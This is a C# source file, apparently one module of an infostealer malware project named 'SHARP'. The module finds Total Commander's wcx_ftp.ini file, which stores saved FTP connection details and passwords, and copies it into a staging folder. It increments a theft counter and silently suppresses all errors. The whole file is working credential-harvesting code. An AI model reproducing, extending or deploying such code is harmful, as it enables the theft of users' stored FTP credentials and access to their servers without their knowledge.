using System.IO;
using System.Threading.Tasks;

namespace SHARP
{
    class TotalCommander
    {
        public static async Task Start(string head)
        {
            try
            {
                string text2 = Help.AppData + "\\GHISLER\\";
                if (Directory.Exists(text2))
                {
                    Directory.CreateDirectory(head + "\\FTP\\Total Commander");
                }
                FileInfo[] files = new DirectoryInfo(text2).GetFiles();
                for (int i = 0; i < files.Length; i++)
                {
                    if (files[i].Name.Contains("wcx_ftp.ini"))
                    {

                        File.Copy(text2 + "wcx_ftp.ini", head + "\\FTP\\Total Commander\\wcx_ftp.ini");
                        Counting.totalcmd++;

                    }
                }
            }
            catch { }
        }
    }
}
